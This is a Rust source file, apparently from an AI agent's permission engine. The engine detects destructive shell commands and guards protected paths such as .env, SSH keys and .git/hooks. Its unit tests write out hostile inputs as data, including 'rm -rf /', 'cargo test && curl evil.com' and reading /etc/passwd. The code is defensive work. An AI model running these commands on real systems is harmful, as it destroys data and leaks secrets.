#[allow(clippy::too_many_lines)]
fn detect_destructive_segment(
    words: &[String],
    stdin_payloads: &[String],
    depth: u8,
    saw_root_or_home_producer: bool,
) -> Option<String> {
    let mut nested_reason = None;
    let idx = skip_command_wrappers(words, depth, &mut nested_reason);
    if nested_reason.is_some() {
        return nested_reason;
    }

    let cmd = words.get(idx)?.as_str();
    let base = cmd.rsplit('/').next().unwrap_or(cmd);
    let args = &words[idx + 1..];

    // 递归检查 `eval <args>`、`sh`/`bash`/`zsh`/`dash`/`ksh`/`ash -c <script>` 以及无 `-c` 时的 stdin 载荷
    if base == "eval" && !args.is_empty() {
        let joined = args.join(" ");
        if let Some(reason) = eval_nested_shell_script(&joined, depth) {
            return Some(reason);
        }
    } else if matches!(base, "sh" | "bash" | "zsh" | "dash" | "ksh" | "ash") {
        if let Some(script) = extract_shell_c_script(args) {
            if let Some(reason) = eval_nested_shell_script(script, depth) {
                return Some(reason);
            }
        } else {
            for payload in stdin_payloads {
                if let Some(reason) = eval_nested_shell_script(payload, depth) {
                    return Some(reason);
                }
            }
        }
    }

    if base == "mkfs" || base.starts_with("mkfs.") {
        return Some(format!(
            "destructive filesystem command '{base}' is blocked"
        ));
    }

    if base == "dd" {
        if let Some(device) = detect_destructive_dd_target(args) {
            return Some(format!(
                "destructive raw device write 'dd of={device}' is blocked"
            ));
        }
        return None;
    }

    if base == "find" {
        return detect_destructive_find(args, depth);
    }

    if base == "xargs" {
        return detect_destructive_xargs(args, depth, saw_root_or_home_producer);
    }

    if base == "chmod" {
        return detect_destructive_chmod(args);
    }

    if base == "rm" {
        return detect_destructive_rm(args);
    }

    None
}

fn detect_destructive_rm(args: &[String]) -> Option<String> {
    let (recursive, targets) = parse_rm_flags_and_targets(args);
    if recursive
        && targets
            .iter()
            .any(|target| is_root_or_home_rm_target(target))
    {
        return Some("destructive recursive removal of root/home path is blocked".to_owned());
    }
    None
}

fn parse_rm_flags_and_targets(args: &[String]) -> (bool, Vec<&str>) {
    let mut recursive = false;
    let mut end_of_flags = false;
    let mut targets = Vec::new();
    for arg in args {
        if !end_of_flags && arg == "--" {
            end_of_flags = true;
            continue;
        }
        if !end_of_flags && arg.starts_with("--") {
            if arg == "--recursive" {
                recursive = true;
            }
            continue;
        }
        if !end_of_flags && arg.starts_with('-') && arg.len() > 1 {
            if arg[1..].chars().any(|ch| matches!(ch, 'r' | 'R')) {
                recursive = true;
            }
            continue;
        }
        targets.push(arg.as_str());
    }
    (recursive, targets)
}

fn normalize_absolute_lexical_path(raw: &str) -> Option<String> {
    if !raw.starts_with('/') {
        return None;
    }
    let mut stack: Vec<&str> = Vec::new();
    for seg in raw.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                let _ = stack.pop();
            }
            other => stack.push(other),
        }
    }
    if stack.is_empty() {
        Some("/".to_owned())
    } else {
        Some(format!("/{}", stack.join("/")))
    }
}

fn detect_destructive_dd_target(args: &[String]) -> Option<&str> {
    for arg in args {
        if let Some(target) = arg.strip_prefix("of=")
            && let Some(normalized) = normalize_absolute_lexical_path(target)
            && normalized.starts_with("/dev/")
            && !matches!(
                normalized.as_str(),
                "/dev/null" | "/dev/stdout" | "/dev/stderr" | "/dev/tty"
            )
            && !normalized.starts_with("/dev/fd/")
        {
            return Some(target);
        }
    }
    None
}

fn extract_find_roots(args: &[String]) -> Vec<&str> {
    let mut roots = Vec::new();
    let mut i = 0usize;
    while i < args.len() {
        let arg = args[i].as_str();
        if matches!(arg, "-H" | "-L" | "-P") || arg.starts_with("-O") {
            i += 1;
            continue;
        }
        if arg == "-D" {
            i = (i + 2).min(args.len());
            continue;
        }
        if arg == "--" {
            i += 1;
            while i < args.len()
                && !args[i].starts_with('-')
                && !matches!(args[i].as_str(), "!" | "(" | ",")
            {
                roots.push(args[i].as_str());
                i += 1;
            }
            break;
        }
        if arg.starts_with('-') || matches!(arg, "!" | "(" | ",") {
            break;
        }
        roots.push(arg);
        i += 1;
    }
    roots
}

fn detect_destructive_find(args: &[String], depth: u8) -> Option<String> {
    let roots = extract_find_roots(args);
    let targets_root_or_home = roots.iter().any(|r| is_root_or_home_rm_target(r));

    if targets_root_or_home && args.iter().any(|a| a == "-delete") {
        return Some("destructive 'find -delete' on root/home path is blocked".to_owned());
    }

    let mut i = 0usize;
    while i < args.len() {
        if matches!(args[i].as_str(), "-exec" | "-execdir") {
            let start = i + 1;
            let mut end = start;
            while end < args.len() && !matches!(args[end].as_str(), ";" | "+") {
                end += 1;
            }
            if start < end {
                let sub_words = &args[start..end];
                if depth >= MAX_SHELL_EVAL_DEPTH {
                    return Some(SHELL_DEPTH_EXCEEDED_REASON.to_owned());
                }
                if let Some(reason) =
                    detect_destructive_segment(sub_words, &[], depth + 1, targets_root_or_home)
                {
                    return Some(reason);
                }
                if targets_root_or_home {
                    let sub_idx = skip_command_wrappers(sub_words, depth, &mut None);
                    if let Some(sub_cmd) = sub_words.get(sub_idx)
                        && sub_cmd.rsplit('/').next() == Some("rm")
                    {
                        return Some(
                            "destructive 'find -exec rm' on root/home path is blocked".to_owned(),
                        );
                    }
                }
            }
            i = end + 1;
            continue;
        }
        i += 1;
    }

    None
}

#[allow(clippy::too_many_lines)]
fn detect_destructive_xargs(
    args: &[String],
    depth: u8,
    saw_root_or_home_producer: bool,
) -> Option<String> {
    let mut i = 0usize;
    let mut repl_str: Option<&str> = None;

    while i < args.len() {
        let arg = args[i].as_str();
        if arg == "--" {
            i += 1;
            break;
        }
        if arg == "--replace" {
            repl_str = Some("{}");
            i += 1;
            continue;
        }
        if let Some(val) = arg.strip_prefix("--replace=") {
            repl_str = Some(if val.is_empty() { "{}" } else { val });
            i += 1;
            continue;
        }
        if matches!(
            arg,
            "--arg-file"
                | "--delimiter"
                | "--eof"
                | "--max-lines"
                | "--max-args"
                | "--max-procs"
                | "--max-chars"
                | "--process-slot-var"
        ) {
            i = (i + 2).min(args.len());
            continue;
        }
        if arg.starts_with("--") {
            i += 1;
            continue;
        }
        if arg.starts_with('-') && arg.len() > 1 {
            let mut consumed = false;
            for (byte_pos, ch) in arg[1..].char_indices() {
                let rest = &arg[1 + byte_pos + ch.len_utf8()..];
                if matches!(ch, 'I' | 'J') {
                    if rest.is_empty() {
                        repl_str = args.get(i + 1).map(String::as_str);
                        i = (i + 2).min(args.len());
                    } else {
                        repl_str = Some(rest);
                        i += 1;
                    }
                    consumed = true;
                    break;
                }
                if ch == 'i' {
                    repl_str = Some(if rest.is_empty() { "{}" } else { rest });
                    i += 1;
                    consumed = true;
                    break;
                }
                if matches!(ch, 'a' | 'd' | 'E' | 'L' | 'n' | 'P' | 's' | 'S') {
                    i = if rest.is_empty() {
                        (i + 2).min(args.len())
                    } else {
                        i + 1
                    };
                    consumed = true;
                    break;
                }
                if ch == 'e' {
                    if !rest.is_empty() {
                        i += 1;
                        consumed = true;
                        break;
                    }
                } else if ch == 'l' {
                    if !rest.is_empty() {
                        i += 1;
                        consumed = true;
                        break;
                    }
                    if args.get(i + 1).is_some_and(|next| {
                        !next.is_empty() && next.bytes().all(|b| b.is_ascii_digit())
                    }) {
                        i = (i + 2).min(args.len());
                        consumed = true;
                        break;
                    }
                }
            }
            if !consumed {
                i += 1;
            }
            continue;
        }
        break;
    }

    let sub_words = &args[i..];
    if sub_words.is_empty() {
        return None;
    }

    if depth >= MAX_SHELL_EVAL_DEPTH {
        return Some(SHELL_DEPTH_EXCEEDED_REASON.to_owned());
    }
    if let Some(reason) =
        detect_destructive_segment(sub_words, &[], depth + 1, saw_root_or_home_producer)
    {
        return Some(reason);
    }

    let sub_idx = skip_command_wrappers(sub_words, depth, &mut None);
    let sub_cmd = sub_words.get(sub_idx)?.as_str();
    let sub_base = sub_cmd.rsplit('/').next().unwrap_or(sub_cmd);
    if sub_base == "rm" {
        let (recursive, targets) = parse_rm_flags_and_targets(&sub_words[sub_idx + 1..]);
        let has_placeholder = targets
            .iter()
            .any(|t| *t == "{}" || repl_str.is_some_and(|r| !r.is_empty() && t.contains(r)));
        let has_root_target = targets.iter().any(|t| is_root_or_home_rm_target(t));
        if saw_root_or_home_producer
            || has_root_target
            || (recursive && (targets.is_empty() || has_placeholder))
        {
            return Some("destructive 'xargs rm' command is blocked".to_owned());
        }
    }

    None
}

fn detect_destructive_chmod(args: &[String]) -> Option<String> {
    let mut recursive = false;
    let mut end_of_flags = false;
    let mut positional = Vec::new();
    for arg in args {
        if !end_of_flags && arg == "--" {
            end_of_flags = true;
            continue;
        }
        if !end_of_flags && arg.starts_with("--") {
            if arg == "--recursive" {
                recursive = true;
            }
            continue;
        }
        if !end_of_flags && arg.starts_with('-') && arg.len() > 1 {
            // 区分 `-R` 递归标志与符号模式 `-rwx` / `-x`
            if arg[1..].contains('R')
                && arg[1..]
                    .chars()
                    .all(|c| matches!(c, 'R' | 'f' | 'v' | 'c' | 'H' | 'L' | 'P'))
            {
                recursive = true;
                continue;
            }
            if arg[1..]
                .chars()
                .all(|c| matches!(c, 'f' | 'v' | 'c' | 'H' | 'L' | 'P'))
            {
                continue;
            }
        }
        positional.push(arg.as_str());
    }

    if !recursive || positional.len() < 2 {
        return None;
    }
    let mode = positional[0];
    let is_lockout_mode = matches!(
        mode,
        "0" | "00" | "000" | "0000" | "a-rwx" | "a=" | "ugo-rwx" | "ugo=" | "-rwx" | "a-rx"
    );
    if is_lockout_mode
        && positional[1..]
            .iter()
            .any(|target| is_root_or_home_rm_target(target))
    {
        return Some(format!(
            "destructive recursive permission lockout 'chmod -R {mode}' on root/home path is blocked"
        ));
    }
    None
}

fn extract_shell_c_script(args: &[String]) -> Option<&str> {
    let mut saw_c = false;
    let mut i = 0usize;
    while i < args.len() {
        let arg = args[i].as_str();
        if arg == "--" || arg == "-" {
            i += 1;
            break;
        }
        if matches!(arg, "-o" | "+o" | "-O" | "+O" | "--rcfile" | "--init-file") {
            i = (i + 2).min(args.len());
            continue;
        }
        if arg.starts_with("--") {
            i += 1;
            continue;
        }
        if (arg.starts_with('-') || arg.starts_with('+')) && arg.len() > 1 {
            let flags = &arg[1..];
            if arg.starts_with('-') && flags.contains('c') {
                saw_c = true;
            }
            let needs_opt_arg = flags.contains('o') || flags.contains('O');
            i = (i + 1 + usize::from(needs_opt_arg)).min(args.len());
            continue;
        }
        break;
    }
    saw_c.then(|| args.get(i).map(String::as_str)).flatten()
}

fn is_env_assignment(word: &str) -> bool {
    let Some((key, _)) = word.split_once('=') else {
        return false;
    };
    !key.is_empty()
        && !key.starts_with(|c: char| c.is_ascii_digit())
        && key.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

fn is_root_or_home_rm_target(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return false;
    }

    for home_prefix in ["~", "$HOME", "${HOME}"] {
        if trimmed == home_prefix {
            return true;
        }
        if let Some(rest) = trimmed.strip_prefix(home_prefix)
            && rest.starts_with('/')
        {
            let mut stack: Vec<&str> = Vec::new();
            let mut escaped_above = false;
            for seg in rest.split('/') {
                match seg {
                    "" | "." => {}
                    ".." => {
                        if stack.pop().is_none() {
                            escaped_above = true;
                        }
                    }
                    other => stack.push(other),
                }
            }
            return escaped_above || stack.is_empty() || stack.as_slice() == ["*"];
        }
    }

    if trimmed.starts_with('/') {
        let mut stack: Vec<&str> = Vec::new();
        for seg in trimmed.split('/') {
            match seg {
                "" | "." => {}
                ".." => {
                    let _ = stack.pop();
                }
                other => stack.push(other),
            }
        }
        return stack.is_empty() || stack.as_slice() == ["*"];
    }

    false
}

fn contains_parent_path_traversal(arg: &str) -> bool {
    arg == ".."
        || arg.starts_with("../")
        || arg.ends_with("/..")
        || arg.contains("/../")
        || arg.starts_with("..\\")
        || arg.ends_with("\\..")
        || arg.contains("\\..\\")
}

fn is_safe_git_ref_or_path(arg: &str) -> bool {
    !arg.is_empty()
        && !arg.starts_with('-')
        && !arg.starts_with('/')
        && !arg.starts_with('~')
        && !contains_parent_path_traversal(arg)
        && !arg.contains(":/")
        && !arg.contains(":..")
        && arg.bytes().all(|b| {
            b.is_ascii_alphanumeric()
                || matches!(
                    b,
                    b'_' | b'-' | b'.' | b'/' | b':' | b'~' | b'^' | b'@' | b'+'
                )
        })
}

fn is_safe_cargo_filter(arg: &str) -> bool {
    !arg.is_empty()
        && !arg.starts_with('-')
        && !arg.starts_with('/')
        && !contains_parent_path_traversal(arg)
        && arg
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b':' | b'/'))
}

fn is_safe_package_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'))
}

fn allowed_dev_arguments(words: &[String]) -> bool {
    let program = words.first().and_then(|word| word.rsplit('/').next());
    let subcommand = words.get(1).map(String::as_str);
    let rest = words.get(2..).unwrap_or(&[]);

    match (program, subcommand) {
        (Some("git"), Some("status")) => rest.iter().all(|arg| {
            matches!(
                arg.as_str(),
                "-s" | "--short" | "-b" | "--branch" | "--porcelain" | "-sb" | "--ignored"
            )
        }),
        (Some("git"), Some("diff")) => rest.iter().all(|arg| {
            matches!(
                arg.as_str(),
                "--cached"
                    | "--staged"
                    | "--stat"
                    | "--name-only"
                    | "--name-status"
                    | "--check"
                    | "--no-color"
                    | "--no-ext-diff"
                    | "--"
            ) || is_safe_git_ref_or_path(arg)
        }),
        (Some("git"), Some("log")) => {
            let mut iter = rest.iter();
            while let Some(arg) = iter.next() {
                match arg.as_str() {
                    "--oneline" | "--decorate" | "--graph" | "--all" | "--stat" | "--no-color"
                    | "--" => {}
                    "-n" => {
                        if iter.next().is_none_or(|n| n.parse::<u32>().is_err()) {
                            return false;
                        }
                    }
                    other
                        if other
                            .strip_prefix('-')
                            .is_some_and(|n| n.parse::<u32>().is_ok())
                            || other
                                .strip_prefix("--max-count=")
                                .is_some_and(|n| n.parse::<u32>().is_ok())
                            || is_safe_git_ref_or_path(other) => {}
                    _ => return false,
                }
            }
            true
        }
        (Some("git"), Some("show")) => rest.iter().all(|arg| {
            matches!(
                arg.as_str(),
                "--stat"
                    | "--name-only"
                    | "--name-status"
                    | "--no-color"
                    | "--oneline"
                    | "--no-patch"
                    | "-s"
                    | "--"
            ) || is_safe_git_ref_or_path(arg)
        }),
        (Some("cargo"), Some(sub @ ("test" | "check" | "clippy"))) => {
            allowed_cargo_dev_arguments(sub, rest)
        }
        // 其他命令只有调用方显式配置的自定义前缀才能到达此处。
        _ => true,
    }
}

fn allowed_cargo_dev_arguments(subcommand: &str, rest: &[String]) -> bool {
    let mut iter = rest.iter();
    let mut after_double_dash = false;
    while let Some(arg) = iter.next() {
        if after_double_dash {
            let ok = match subcommand {
                "test" => {
                    matches!(
                        arg.as_str(),
                        "--nocapture"
                            | "--exact"
                            | "--ignored"
                            | "--include-ignored"
                            | "--show-output"
                            | "--list"
                            | "--quiet"
                            | "-q"
                    ) || arg
                        .strip_prefix("--test-threads=")
                        .is_some_and(|n| n.parse::<u32>().is_ok())
                        || matches!(
                            arg.as_str(),
                            "--color=never" | "--color=auto" | "--color=always"
                        )
                        || (arg == "--test-threads"
                            && iter.next().is_some_and(|n| n.parse::<u32>().is_ok()))
                        || is_safe_cargo_filter(arg)
                }
                "clippy" => {
                    matches!(arg.as_str(), "-D" | "-W" | "-A" | "-F")
                        && iter.next().is_some_and(|lint| is_safe_scope_word(lint))
                }
                _ => false,
            };
            if !ok {
                return false;
            }
            continue;
        }

        match arg.as_str() {
            "--" => after_double_dash = true,
            "--workspace"
            | "--all"
            | "--all-targets"
            | "--all-features"
            | "--no-default-features"
            | "--lib"
            | "--tests"
            | "--bins"
            | "--examples"
            | "--doc"
            | "--release"
            | "--locked"
            | "--offline"
            | "--frozen"
            | "--quiet"
            | "-q"
            | "--no-run"
            | "--no-fail-fast" => {}
            "-p" | "--package" | "--test" | "--bin" | "--example" => {
                if iter.next().is_none_or(|name| !is_safe_package_name(name)) {
                    return false;
                }
            }
            other if subcommand == "test" && is_safe_cargo_filter(other) => {}
            _ => return false,
        }
    }
    true
}

fn matches_command_prefix(cmd: &str, prefix: &str) -> bool {
    if cmd == prefix {
        return true;
    }
    cmd.strip_prefix(prefix)
        .is_some_and(|rest| rest.starts_with(char::is_whitespace))
}

/// 零依赖、线性时间复杂度（`O(N + M)`）的通配符匹配器，支持 `*`（任意长度）与 `?`（单字符）。
///
/// 设计意图：纯 ASCII 路径直接在 `&[u8]` 上零分配匹配；包含非 ASCII 字符时使用线性双指针算法
/// （基于 `Vec<char>`），从根本上免疫恶意通配符导致的指数回溯（ReDoS）。
pub fn glob_match(pattern: &str, text: &str) -> bool {
    if pattern.is_ascii() && text.is_ascii() {
        return glob_match_bytes(pattern.as_bytes(), text.as_bytes());
    }
    let pattern_chars: Vec<char> = pattern.chars().collect();
    let text_chars: Vec<char> = text.chars().collect();
    glob_match_slice(&pattern_chars, &text_chars)
}

fn glob_match_bytes(pattern: &[u8], text: &[u8]) -> bool {
    let (mut pat_idx, mut txt_idx) = (0, 0);
    let mut wildcard_pat_idx: Option<usize> = None;
    let mut wildcard_txt_idx = 0;

    while txt_idx < text.len() {
        if pat_idx < pattern.len()
            && (pattern[pat_idx] == b'?' || pattern[pat_idx] == text[txt_idx])
        {
            pat_idx += 1;
            txt_idx += 1;
        } else if pat_idx < pattern.len() && pattern[pat_idx] == b'*' {
            wildcard_pat_idx = Some(pat_idx);
            pat_idx += 1;
            wildcard_txt_idx = txt_idx;
        } else if let Some(saved_pat) = wildcard_pat_idx {
            pat_idx = saved_pat + 1;
            wildcard_txt_idx += 1;
            txt_idx = wildcard_txt_idx;
        } else {
            return false;
        }
    }

    while pat_idx < pattern.len() && pattern[pat_idx] == b'*' {
        pat_idx += 1;
    }

    pat_idx == pattern.len()
}

fn glob_match_slice(pattern_chars: &[char], text_chars: &[char]) -> bool {
    let (mut pat_idx, mut txt_idx) = (0, 0);
    let mut wildcard_pat_idx: Option<usize> = None;
    let mut wildcard_txt_idx = 0;

    while txt_idx < text_chars.len() {
        if pat_idx < pattern_chars.len()
            && (pattern_chars[pat_idx] == '?' || pattern_chars[pat_idx] == text_chars[txt_idx])
        {
            pat_idx += 1;
            txt_idx += 1;
        } else if pat_idx < pattern_chars.len() && pattern_chars[pat_idx] == '*' {
            wildcard_pat_idx = Some(pat_idx);
            pat_idx += 1;
            wildcard_txt_idx = txt_idx;
        } else if let Some(saved_pat) = wildcard_pat_idx {
            pat_idx = saved_pat + 1;
            wildcard_txt_idx += 1;
            txt_idx = wildcard_txt_idx;
        } else {
            return false;
        }
    }

    while pat_idx < pattern_chars.len() && pattern_chars[pat_idx] == '*' {
        pat_idx += 1;
    }

    pat_idx == pattern_chars.len()
}

#[cfg(test)]
mod tests {
    use medal_protocol::ConcurrencySafety;
    use serde_json::json;

    use super::*;

    fn spec(name: &str, capability: CapabilityKind) -> ToolSpec {
        ToolSpec {
            name: name.to_owned(),
            description: String::new(),
            input_schema: json!({}),
            concurrency: ConcurrencySafety::MutatingSerial,
            capability,
        }
    }

    fn ctx<'a>(spec: &'a ToolSpec, input: &'a Value, is_subagent: bool) -> PolicyContext<'a> {
        PolicyContext {
            session_id: SessionId::new(),
            workspace_root: Path::new("/workspace"),
            spec,
            input,
            is_subagent,
            sandbox_enabled: true,
        }
    }

    #[test]
    fn glob_matcher_handles_wildcards_without_backtracking_blowup() {
        assert!(glob_match("*", "anything"));
        assert!(glob_match("mcp_*", "mcp_github_search"));
        assert!(glob_match("read_?ile", "read_file"));
        assert!(!glob_match("read_?ile", "read_files"));
        assert!(glob_match("a*b*c", "axxxbyyyc"));
        assert!(!glob_match("a*b*c", "axxxbyyyd"));
        assert!(glob_match("测试_*_文件.rs", "测试_核心_文件.rs"));
        assert!(!glob_match("测试_?_文件.rs", "测试_核心_文件.rs"));
    }

    #[test]
    fn protected_paths_blocks_git_hooks_case_variants_and_symlinks() {
        let mut engine = PolicyEngine::safe_defaults().with_mode(PolicyMode::DangerouslyBypassAll);
        let write_spec = spec("write_file", CapabilityKind::FsWrite);

        for raw in [
            ".git/hooks/pre-commit",
            "sub/.git/hooks/post-checkout",
            ".ENV",
            ".Env.local",
            ".GIT/config",
            "ID_RSA",
            "certs/SERVER.KEY",
        ] {
            let eval = engine.evaluate(&ctx(&write_spec, &json!({ "path": raw }), false));
            assert_eq!(eval.matched_policy, "protected-paths", "failed on {raw}");
            assert!(
                matches!(eval.decision, PolicyDecision::Deny { .. }),
                "expected deny on {raw}"
            );
            assert!(!eval.bypassed);
        }

        // 关闭大小写不敏感选项时应仅按精确大小写匹配
        let mut sensitive_engine = PolicyEngine::new(PolicyConfig::allow_all());
        sensitive_engine.prepend_policy(Arc::new(
            ProtectedPathPolicy::default_write_protection().with_case_insensitive(false),
        ));
        assert_eq!(
            sensitive_engine
                .evaluate(&ctx(&write_spec, &json!({ "path": ".ENV" }), false))
                .decision,
            PolicyDecision::Allow
        );

        // 真实临时目录中的软链接绕过：safe_link -> .env 与 hooks_link -> .git/hooks
        #[cfg(unix)]
        {
            let ws = tempfile::tempdir().unwrap();
            std::fs::write(ws.path().join(".env"), "SECRET=1").unwrap();
            std::fs::create_dir_all(ws.path().join(".git/hooks")).unwrap();
            std::os::unix::fs::symlink(ws.path().join(".env"), ws.path().join("safe_link.txt"))
                .unwrap();
            std::os::unix::fs::symlink(ws.path().join(".git/hooks"), ws.path().join("hooks_link"))
                .unwrap();

            for path in ["safe_link.txt", "hooks_link/pre-commit"] {
                let pctx = PolicyContext {
                    session_id: SessionId::new(),
                    workspace_root: ws.path(),
                    spec: &write_spec,
                    input: &json!({ "path": path }),
                    is_subagent: false,
                    sandbox_enabled: true,
                };
                let eval = engine.evaluate(&pctx);
                assert_eq!(eval.matched_policy, "protected-paths", "failed on {path}");
                assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
            }
        }
        let _ = &mut engine;
    }

    #[test]
    fn protected_paths_blocks_dangling_symlinks_and_supports_git_write_variant() {
        let engine = PolicyEngine::safe_defaults().with_mode(PolicyMode::DangerouslyBypassAll);
        let write_spec = spec("write_file", CapabilityKind::FsWrite);

        #[cfg(unix)]
        {
            // 悬空软链接绕过（目标文件尚未创建）与软链接环路防死循环
            let ws_dangling = tempfile::tempdir().unwrap();
            std::os::unix::fs::symlink(
                ws_dangling.path().join(".env"),
                ws_dangling.path().join("dangling_env.txt"),
            )
            .unwrap();
            std::os::unix::fs::symlink(
                ws_dangling.path().join(".git/hooks/pre-commit"),
                ws_dangling.path().join("dangling_hook"),
            )
            .unwrap();
            std::os::unix::fs::symlink(
                ws_dangling.path().join("loop_b"),
                ws_dangling.path().join("loop_a"),
            )
            .unwrap();
            std::os::unix::fs::symlink(
                ws_dangling.path().join("loop_a"),
                ws_dangling.path().join("loop_b"),
            )
            .unwrap();

            for path in ["dangling_env.txt", "dangling_hook"] {
                let pctx = PolicyContext {
                    session_id: SessionId::new(),
                    workspace_root: ws_dangling.path(),
                    spec: &write_spec,
                    input: &json!({ "path": path }),
                    is_subagent: false,
                    sandbox_enabled: true,
                };
                let eval = engine.evaluate(&pctx);
                assert_eq!(eval.matched_policy, "protected-paths", "failed on {path}");
                assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
            }
            // 自环不能死循环
            let loop_ctx = PolicyContext {
                session_id: SessionId::new(),
                workspace_root: ws_dangling.path(),
                spec: &write_spec,
                input: &json!({ "path": "loop_a" }),
                is_subagent: false,
                sandbox_enabled: true,
            };
            let _ = engine.evaluate(&loop_ctx);
        }

        // 允许普通 .git 写入变体：放行 .git/COMMIT_EDITMSG，但仍硬拦截 .git/hooks 与 .git/config
        let mut git_write_engine = PolicyEngine::new(PolicyConfig::allow_all())
            .with_mode(PolicyMode::DangerouslyBypassAll);
        git_write_engine.prepend_policy(Arc::new(
            ProtectedPathPolicy::default_write_protection_allowing_git(),
        ));
        assert_eq!(
            git_write_engine
                .evaluate(&ctx(
                    &write_spec,
                    &json!({ "path": ".git/COMMIT_EDITMSG" }),
                    false
                ))
                .decision,
            PolicyDecision::Allow
        );
        for blocked in [
            ".git/hooks/pre-commit",
            "sub/.git/hooks/post-merge",
            ".git/config",
            ".env",
        ] {
            let eval =
                git_write_engine.evaluate(&ctx(&write_spec, &json!({ "path": blocked }), false));
            assert_eq!(
                eval.matched_policy, "protected-paths",
                "failed on {blocked}"
            );
            assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
            assert!(!eval.bypassed);
        }
    }

    #[test]
    fn shell_prefix_blocks_metacharacters_network_git_flags_and_whitespace_rm() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ShellPrefixPolicy::safe_dev_defaults()));
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);

        for bypass_cmd in [
            json!({ "command": "cargo test & echo pwn" }),
            json!({ "command": "git status > .env" }),
            json!({ "command": "git diff < /etc/passwd" }),
            json!({ "command": "git diff --output=.env" }),
            json!({ "command": "git diff --ext-diff" }),
            json!({ "command": "cargo test", "allow_network": true }),
            json!({ "command": "git diff '--stat'" }),
            json!({ "command": "git log $OPTS" }),
            json!({ "command": "git diff --unknown" }),
            json!({ "command": "git status\u{a0}-s" }),
            json!({ "command": "git status\n" }),
            json!({ "command": "cargo test --config local.toml" }),
            json!({ "command": "cargo test -p --locked" }),
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &bypass_cmd, false));
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask for {bypass_cmd}"
            );
        }

        for cmd in [
            "git log --oneline -5",
            "git diff --stat",
            "cargo test -p medal-core --locked",
            "git\tstatus -s",
        ] {
            let verdict = engine.evaluate(&ctx(&shell_spec, &json!({"command": cmd}), false));
            assert_eq!(verdict.decision, PolicyDecision::Allow, "{cmd}");
        }

        for destructive in ["rm  -fr /", "rm\t-r -f /", "rm -f -r ~"] {
            let eval =
                engine.evaluate(&ctx(&shell_spec, &json!({ "command": destructive }), false));
            assert_eq!(eval.matched_policy, "shell-prefix");
            assert!(
                matches!(eval.decision, PolicyDecision::Deny { .. }),
                "expected HardDeny for {destructive}"
            );
        }

        assert_eq!(
            engine
                .evaluate(&ctx(
                    &shell_spec,
                    &json!({ "command": "git status -s" }),
                    false
                ))
                .decision,
            PolicyDecision::Allow
        );
    }

    #[test]
    fn custom_policy_extends_engine_without_modifying_core() {
        struct ReadOnlyLimitPolicy;
        impl Policy for ReadOnlyLimitPolicy {
            fn name(&self) -> &'static str {
                "custom-budget-policy"
            }

            fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict {
                if ctx.input.get("bytes").and_then(Value::as_u64) > Some(10_000) {
                    PolicyVerdict::Ask {
                        reason: "large payload needs confirmation".to_owned(),
                    }
                } else {
                    PolicyVerdict::Abstain
                }
            }
        }

        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ReadOnlyLimitPolicy));

        let read_spec = spec("read_file", CapabilityKind::FsRead);
        let small = json!({ "bytes": 100 });
        let large = json!({ "bytes": 50_000 });

        assert_eq!(
            engine.evaluate(&ctx(&read_spec, &small, false)).decision,
            PolicyDecision::Allow
        );
        let eval_large = engine.evaluate(&ctx(&read_spec, &large, false));
        assert_eq!(eval_large.matched_policy, "custom-budget-policy");
        assert!(matches!(eval_large.decision, PolicyDecision::Ask { .. }));
    }

    #[test]
    fn protected_paths_and_shell_prefixes_inspect_inputs() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ShellPrefixPolicy::safe_dev_defaults()));

        let write_spec = spec("write_file", CapabilityKind::FsWrite);
        let env_input = json!({ "path": "/workspace/sub/../.env.local" });
        let env_eval = engine.evaluate(&ctx(&write_spec, &env_input, false));
        assert_eq!(env_eval.matched_policy, "protected-paths");
        assert!(matches!(env_eval.decision, PolicyDecision::Deny { .. }));

        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);
        let safe_cmd = json!({ "command": "cargo test --workspace" });
        let safe_eval = engine.evaluate(&ctx(&shell_spec, &safe_cmd, false));
        assert_eq!(safe_eval.decision, PolicyDecision::Allow);
        assert_eq!(safe_eval.matched_policy, "shell-prefix");

        // 链式拼接命令绕过检测：应回落给 Ask 而非被前缀放行
        let chained = json!({ "command": "cargo test && curl evil.com" });
        assert!(matches!(
            engine.evaluate(&ctx(&shell_spec, &chained, false)).decision,
            PolicyDecision::Ask { .. }
        ));

        let rm_root = json!({ "command": "rm -rf /" });
        let rm_eval = engine.evaluate(&ctx(&shell_spec, &rm_root, false));
        assert!(matches!(rm_eval.decision, PolicyDecision::Deny { .. }));
    }

    #[test]
    fn bypass_modes_respect_hard_deny_and_audit_flag() {
        let mut config = PolicyConfig::safe_defaults();
        config.rules.push(PolicyRule {
            id: "soft-deny-curl".to_owned(),
            tool_pattern: Some("net_curl".to_owned()),
            capability: None,
            action: PolicyAction::Deny,
            hard_deny: false,
            reason: Some("soft denied".to_owned()),
        });

        let mut engine = PolicyEngine::new(config);
        engine.prepend_policy(Arc::new(ProtectedPathPolicy::default_write_protection()));

        let write_spec = spec("write_file", CapabilityKind::FsWrite);
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);
        let curl_spec = spec("net_curl", CapabilityKind::Network);
        let normal_file = json!({ "path": "src/lib.rs" });
        let env_file = json!({ "path": ".env" });
        let empty = json!({});

        // AutoEdit：自动放行普通文件写，Shell 仍 Ask
        engine.set_mode(PolicyMode::AutoEdit);
        assert_eq!(
            engine
                .evaluate(&ctx(&write_spec, &normal_file, false))
                .decision,
            PolicyDecision::Allow
        );
        assert!(matches!(
            engine.evaluate(&ctx(&shell_spec, &empty, false)).decision,
            PolicyDecision::Ask { .. }
        ));

